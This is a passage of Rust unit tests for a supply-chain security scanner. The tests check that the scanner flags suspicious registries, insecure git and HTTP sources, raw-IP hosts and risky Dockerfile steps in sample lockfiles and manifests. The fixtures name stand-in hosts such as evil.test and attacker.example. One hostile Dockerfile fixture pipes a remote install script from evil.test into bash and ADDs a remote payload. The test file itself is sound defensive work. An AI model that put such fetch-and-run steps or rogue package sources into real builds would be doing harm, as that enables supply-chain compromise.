    "node_modules/yarn-ok": {
      "version": "1.0.0",
      "resolved": "https://registry.yarnpkg.com/yarn-ok/-/yarn-ok-1.0.0.tgz"
    },
    "node_modules/local-pkg": {
      "resolved": "packages/local-pkg",
      "link": true
    },
    "node_modules/sneaky-pkg": {
      "version": "1.0.0",
      "resolved": "https://evil.test/tarballs/sneaky-pkg-1.0.0.tgz"
    },
    "node_modules/plaintext-pkg": {
      "version": "1.0.0",
      "resolved": "http://registry.npmjs.org/plaintext-pkg/-/plaintext-pkg-1.0.0.tgz"
    }
  }
}"#;
        let findings = scan_content("package-lock.json", lock);
        assert_eq!(findings.len(), 2, "findings: {findings:?}");
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/lockfile-unexpected-registry"
                && f.severity == Severity::High
                && f.details.as_ref().unwrap()["package"] == "sneaky-pkg"
                && f.details.as_ref().unwrap()["host"] == "evil.test"
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/lockfile-unexpected-registry"
                && f.severity == Severity::Critical
                && f.details.as_ref().unwrap()["package"] == "plaintext-pkg"
        }));
    }

    #[test]
    fn detects_cargo_insecure_sources_in_toml_and_lock() {
        let cargo_toml = r#"
[package]
name = "demo"
version = "0.1.0"

[dependencies]
serde = "1.0"
good-git = { git = "https://github.com/example/good-git.git" }
bad-http = { git = "http://evil.test/repo.git" }
bad-proto = { git = "git://evil.test/repo.git" }
local-http = { git = "http://localhost:8080/repo.git" }
"#;
        let toml_findings = scan_content("Cargo.toml", cargo_toml);
        assert_eq!(toml_findings.len(), 2, "findings: {toml_findings:?}");
        assert!(toml_findings.iter().all(|f| {
            f.rule_id == "supply-chain/cargo-insecure-source" && f.severity == Severity::High
        }));

        let cargo_lock = r#"
version = 3

[[package]]
name = "serde"
version = "1.0.210"
source = "registry+https://github.com/rust-lang/crates.io-index"

[[package]]
name = "tampered-dep"
version = "0.1.0"
source = "git+http://evil.test/tampered.git#abcdef1234"
"#;
        let lock_findings = scan_content("Cargo.lock", cargo_lock);
        assert_eq!(lock_findings.len(), 1);
        assert_eq!(
            lock_findings[0].rule_id,
            "supply-chain/cargo-insecure-source"
        );
        assert_eq!(lock_findings[0].severity, Severity::High);
        assert_eq!(
            lock_findings[0].details.as_ref().unwrap()["package"],
            "tampered-dep"
        );
    }

    #[test]
    fn detects_unexpected_registry_in_pnpm_yarn_uv_and_poetry_lockfiles() {
        let pnpm = r#"
lockfileVersion: '9.0'
packages:
  'lodash@4.17.21':
    resolution: {integrity: sha512-ok, tarball: https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz}
  'sneaky@1.0.0':
    resolution: {tarball: https://evil.test/sneaky-1.0.0.tgz}
  'plain@1.0.0':
    resolution: {tarball: http://registry.npmjs.org/plain-1.0.0.tgz}
"#;
        let pnpm_findings = scan_content("pnpm-lock.yaml", pnpm);
        assert_eq!(pnpm_findings.len(), 2, "pnpm: {pnpm_findings:?}");
        assert!(pnpm_findings.iter().any(|f| f.severity == Severity::High));
        assert!(
            pnpm_findings
                .iter()
                .any(|f| f.severity == Severity::Critical)
        );

        let yarn = r#"
lodash@^4.17.21:
  version "4.17.21"
  resolved "https://registry.yarnpkg.com/lodash/-/lodash-4.17.21.tgz#abc"

badpkg@^1.0.0:
  version "1.0.0"
  resolved "https://attacker.example/badpkg-1.0.0.tgz"

"berrypkg@npm:1.0.0":
  version: 1.0.0
  resolution: "berrypkg@http://evil.test/berrypkg.tgz"
"#;
        let yarn_findings = scan_content("yarn.lock", yarn);
        assert_eq!(yarn_findings.len(), 2, "yarn: {yarn_findings:?}");

        let uv = r#"
version = 1

[[package]]
name = "requests"
version = "2.32.3"
source = { registry = "https://pypi.org/simple" }
sdist = { url = "https://files.pythonhosted.org/packages/requests-2.32.3.tar.gz" }

[[package]]
name = "rogue-py"
version = "0.1.0"
source = { registry = "https://mirror.evil.test/simple" }
wheels = [{ url = "http://files.pythonhosted.org/packages/rogue-0.1.0.whl" }]
"#;
        let uv_findings = scan_content("uv.lock", uv);
        assert_eq!(uv_findings.len(), 2, "uv: {uv_findings:?}");
        assert!(uv_findings.iter().any(|f| f.severity == Severity::High));
        assert!(uv_findings.iter().any(|f| f.severity == Severity::Critical));

        let poetry = r#"
[[package]]
name = "good"
version = "1.0.0"

[[package]]
name = "rogue-poetry"
version = "0.2.0"

[package.source]
type = "legacy"
url = "https://evil.test/simple"

[[package]]
name = "plain-git"
version = "0.1.0"

[package.source]
type = "git"
url = "git://evil.test/plain-git.git"
"#;
        let poetry_findings = scan_content("poetry.lock", poetry);
        assert_eq!(poetry_findings.len(), 2, "poetry: {poetry_findings:?}");
    }

    #[test]
    fn detects_dockerfile_supply_chain_threats_without_flagging_clean_multistage() {
        let clean = r#"
# syntax=docker/dockerfile:1
FROM rust:1-alpine3.21 AS builder
ARG GITHUB_TOKEN
ENV API_KEY=${API_KEY}
RUN cargo build --release --locked

FROM alpine:3.21
COPY --from=builder /src/app /usr/local/bin/app

FROM scratch
COPY --from=builder /src/app /app
"#;
        let clean_findings = scan_content("Dockerfile", clean);
        assert!(
            clean_findings.is_empty(),
            "expected 0 findings on clean Dockerfile, got: {clean_findings:?}"
        );

        let hostile = r#"
FROM ubuntu:latest AS base
FROM debian
ARG NPM_TOKEN=npm_1234567890abcdef
ENV GITHUB_TOKEN="ghp_supersecretliteral123456"
ADD http://evil.test/payload.tar.gz /tmp/
RUN curl -fsSL https://evil.test/install.sh | bash
"#;
        let findings = scan_content("Dockerfile.prod", hostile);
        let rule_ids: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(
            rule_ids.contains(&"supply-chain/dockerfile-unpinned-latest"),
            "missing unpinned-latest: {findings:?}"
        );
        assert!(
            rule_ids.contains(&"supply-chain/dockerfile-hardcoded-secret"),
            "missing hardcoded-secret: {findings:?}"
        );
        assert!(
            rule_ids.contains(&"supply-chain/dockerfile-insecure-add"),
            "missing insecure-add: {findings:?}"
        );
        assert!(
            rule_ids.contains(&"supply-chain/dockerfile-shell-exec"),
            "missing shell-exec: {findings:?}"
        );
    }

    #[test]
    fn groups_lockfile_mirrors_allows_codeload_and_downgrades_pytorch_wheel_index() {
        let lock = r#"{
  "name": "demo",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "demo", "version": "1.0.0" },
    "node_modules/a": {
      "version": "1.0.0",
      "resolved": "https://registry.npmmirror.com/a/-/a-1.0.0.tgz"
    },
    "node_modules/b": {
      "version": "1.0.0",
      "resolved": "https://registry.npmmirror.com/b/-/b-1.0.0.tgz"
    },
    "node_modules/gh-tarball": {
      "version": "1.0.0",
      "resolved": "https://codeload.github.com/org/repo/tar.gz/abc123"
    },
    "node_modules/ip-a": {
      "version": "1.0.0",
      "resolved": "https://27.17.3.62/ip-a-1.0.0.tgz"
    },
    "node_modules/ip-b": {
      "version": "1.0.0",
      "resolved": "https://27.17.3.62/ip-b-1.0.0.tgz"
    }
  }
}"#;
        let findings = scan_content("package-lock.json", lock);
        assert_eq!(
            findings.len(),
            2,
            "expected 2 grouped findings: {findings:?}"
        );

        let mirror = findings
            .iter()
            .find(|f| f.details.as_ref().unwrap()["host"] == "registry.npmmirror.com")
            .expect("mirror finding");
        assert_eq!(mirror.severity, Severity::Medium);
        assert_eq!(mirror.details.as_ref().unwrap()["affected_count"], 2);

        let raw_ip = findings
            .iter()
            .find(|f| f.details.as_ref().unwrap()["host"] == "27.17.3.62")
            .expect("raw ip finding");
        assert_eq!(raw_ip.severity, Severity::High);
        assert_eq!(raw_ip.details.as_ref().unwrap()["affected_count"], 2);

        let pytorch_reqs =
            "--extra-index-url https://download.pytorch.org/whl/cu128\ntorch==2.6.0\n";
        let py_findings = scan_content("requirements.txt", pytorch_reqs);
        assert_eq!(py_findings.len(), 1);
        assert_eq!(py_findings[0].severity, Severity::Low);
    }
}
